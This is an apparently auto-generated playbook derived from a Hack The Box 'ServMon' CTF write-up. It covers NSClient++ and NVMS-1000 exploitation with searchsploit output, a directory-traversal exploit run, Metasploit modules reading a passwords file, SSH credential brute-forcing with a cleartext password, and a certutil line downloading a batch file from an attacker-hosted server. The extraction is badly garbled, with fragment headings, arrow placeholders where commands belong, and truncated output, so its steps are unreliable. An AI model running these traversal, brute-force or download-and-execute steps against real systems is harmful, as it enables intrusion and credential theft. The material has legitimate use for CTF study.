# ServMon - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-442C4F785F69EFFF`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Servmon/servmon-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Servmon/servmon-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for ServMon - Write-up.

## Concept

Reproduce the documented solution for ServMon - Write-up and recover the flag.

## Objective

Reproduce the documented solution for ServMon - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- exploit:
- to Linux).
- reliable like the host file.
- MSF can’t list shares either. Let’s verify it is supporting SMBv2:

## Tools

nmap, curl, netcat, python, strings, file, smbclient, crackmapexec

## Phases

### exploitation: exploit:

→ , → , , → , → , → , → , → , → , →

**Expected:** $ searchsploit --id NSClient
----------------------------------------------------------------------------------------------
-----
...
---------------------------------
...
Exploit Title
| EDB-ID
...
----------------------------------------------------------------------------------------------
-----
...
---------------------------------
...
NSClient++ {target_ip} - Authenticated Remote Code Execution
| 48360
...
NSClient++ {target_ip} - Privilege Escalation
| 46802
...
----------------------------------------------------------------------------------------------
-----
...
---------------------------------
...
Shellcodes: No Results
...
$ searchsploit -p 46802
Exploit: NSClient++ {target_ip} - Privilege Escalation
URL: https://www.exploit-db.com/exploits/46802
Path: /usr/share/exploitdb/exploits/windows/local/46802.txt
File Type: ASCII text, with very long lines, with CRLF line terminators

### analysis: to Linux).

→ ,

**Expected:** $ cat /usr/share/exploitdb/exploits/hardware/webapps/48311.py | dos2unix -c iso -q | python2 -
dos2unix: active code page: 0
...
Usage : python exploit.py url filename outputname
Example : python exploit.py http://{target_ip}/ windows/win.ini win.ini
...
$ cat /usr/share/exploitdb/exploits/hardware/webapps/48311.py | dos2unix -c iso -q | python2 -
http://{target_ip}/ windows/win.ini win.ini
...
dos2unix: active code page: 0
Host not vulnerable to Directory Traversal!

### analysis: reliable like the host file.

, →

**Expected:** $ cat /usr/share/exploitdb/exploits/hardware/webapps/48311.py | dos2unix -c iso -q | python2 -
http://{target_ip}/ Windows/System32/drivers/etc/hosts hosts.txt
...
dos2unix: active code page: 0
...
Directory Traversal Succeeded
...
Saving Output
...
$ cat hosts.txt

fail

### analysis: MSF can’t list shares either. Let’s verify it is supporting SMBv2:

→ ,

**Expected:** msf5 auxiliary(scanner/smb/smb2) > set RHOSTS {target_ip}
RHOSTS => {target_ip}
msf5 auxiliary(scanner/smb/smb2) > run
...
[+] {target_ip}:445
- {target_ip} supports SMB 2 [dialect 255.2] and has been online
for 3676767 hours
...
[*] {target_ip}:445
- Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

### analysis: •

, →

**Expected:** Nathan/Notes to do.txt
...
Confidential.txt
...
Nathan,
...
I left your Passwords.txt file on your Desktop. Please remove this once you have edited it
yourself and place it back into the secure folder.
...
Regards
...
Nadine
...
Notes to do.txt
...
1) Change the password for NVMS - Complete
2) Lock down the NSClient Access - Complete
3) Upload the passwords
4) Remove public access to NVMS
5) Place the secret files in SharePoint

### analysis: thanks to the information we got on the FTP.

→ ,

**Expected:** $ cat /usr/share/exploitdb/exploits/hardware/webapps/48311.py | dos2unix -c iso -q | python2 -
http://{target_ip}/ Users/Nathan/Desktop/Passwords.txt passwords.txt
...
dos2unix: active code page: 0
Host not vulnerable to Directory Traversal!

### analysis: With curl no result either:

, → , →

**Expected:** $ curl
'http://{target_ip}/../../../../../../../../../../../../../Users/Nathan/Desktop/Passwords.txt'
...
--head
...
HTTP/1.1 404 Not Found
Content-type: text/html
Content-Length: 0
Connection: close
AuthInfo:

### analysis: we get the file (WTF):

→ , , → → , → , , →

**Expected:** msf5 > search NVMS
...
Matching Modules
================
...
# Name
Disclosure Date Rank
Check Description
- ----
--------------- ----
----- -----------
0 auxiliary/scanner/http/tvt_nvms_traversal 2019-12-12
normal No
TVT NVMS-1000
Directory Traversal
...
msf5 > use 0
msf5 auxiliary(scanner/http/tvt_nvms_traversal) > options
...
Module options (auxiliary/scanner/http/tvt_nvms_traversal):
...
Name
Current Setting
Required Description
----
---------------
-------- -----------
DEPTH
13
yes
Depth for Path Traversal
FILEPATH
/windows/win.ini yes
The path to the file to read
Proxies
no
A proxy chain of format
type:host:port[,type:host:port][...]
...
RHOSTS
yes
The target host(s), range CIDR identifier, or hosts
file with syntax 'file:'
...
RPORT
80
yes
The target port (TCP)
SSL
false
no
Negotiate SSL/TLS for outgoing connections
TARGETURI /
yes
The base URI path of nvms
THREADS
1
yes
The number of concurrent threads (max one per host)
VHOST
no
HTTP server virtual host
...
msf5 auxiliary(scanner/http/tvt_nvms_traversal) > set RHOSTS {target_ip}
RHOSTS => {target_ip}
msf5 auxiliary(scanner/http/tvt_nvms_traversal) > set FILEPATH
/Users/Nathan/Desktop/Passwords.txt
...
FILEPATH => /

### analysis: module.

→ , , → , → , → , → , → , → , →

**Expected:** msf5 auxiliary(scanner/ssh/ssh_login) > set RHOSTS {target_ip}
RHOSTS => {target_ip}
msf5 auxiliary(scanner/ssh/ssh_login) > set PASS_FILE
/home/noraj/.msf4/loot/20200611175532_default_10.10.10.184_nvms.traversal_675310.txt
...
PASS_FILE =>
/home/noraj/.msf4/loot/20200611175532_default_10.10.10.184_nvms.traversal_675310.txt
...
msf5 auxiliary(scanner/ssh/ssh_login) > set USER_FILE
/home/noraj/CTF/HackTheBox/machines/ServMon/usernames.txt
...
USER_FILE => /home/noraj/CTF/HackTheBox/machines/ServMon/usernames.txt
msf5 auxiliary(scanner/ssh/ssh_login) > run
...
[+] {target_ip}:22 - Success: 'nadine:L1k3B1gBut7s@W0rk' ''id' is not recognized as an
internal or external command, operable program or batch file. '
...
[*] Command shell session 1 opened ({target_ip}:45331 -> {target_ip}:22) at 2020-06-11
18:10:19 +0200
...
[-] {target_ip}:22 - While a session may have opened, it may be bugged. If you experience
issues with it, re-run this module with 'set gatherproof off'. Also consider submitting
...
an issue at github.com/rapid7/metasploit-framework with device details so it can be
...
handled in the future.
...
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution

### analysis: 2020-08-06

→ , → , , → , → , → → , → ,

```python
; External scripts - A list of scripts available to run from the CheckExternalScripts module.
Syntax is:
```

**Expected:** CheckExternalScripts
=
enabled
...
; Script wrappings - A list of templates for defining script commands. Enter any command line
here and they will be expanded by scripts placed under the wrapped scripts section.
...
%SCRIPT% will be replaced by the actual script an %ARGS% will be replaced by any given
...
arguments.
...
[/settings/external scripts/wrappings]
...
; Batch file - Command used for executing wrapped batch files
bat
=
scripts\\%SCRIPT% %ARGS%
...
; Visual basic script - Command line used for wrapped vbs scripts
vbs
=
cscript.exe //T:
30
//NoLogo scripts\\lib\\wrapper.vbs %SCRIPT% %ARGS%
...
; POWERSHELL WRAPPING - Command line used for executing wrapped ps1 (powershell) scripts
ps1
=
cmd /c echo If (-Not (Test-Path "scripts\%SCRIPT%") ) { Write-Host "UNKNOWN: Script
...
"%SCRIPT%
...
" not found."; exit(
3
) }; scripts\%SCRIPT% $ARGS$; exit($lastexitcode) |
...
powershell.exe /noprofile -command -
...
command=script arguments
...
[/settings/external scripts/scripts]
...
; Schedules - Section for the Scheduler module.
[/settings/scheduler/schedules]
...
; Undocumented key
foobar
=
command = foobar
...
; External script settings - General settings for the external scripts

## Failed Approaches / Negative Results

- certutil.exe -urlcache -split -f http://{target_ip}:8000/noraj.bat no ...
- ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
- CategoryInfo
- FullyQualifiedErrorId : ScriptContainedMaliciousContent

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Servmon/servmon-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Servmon/servmon-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
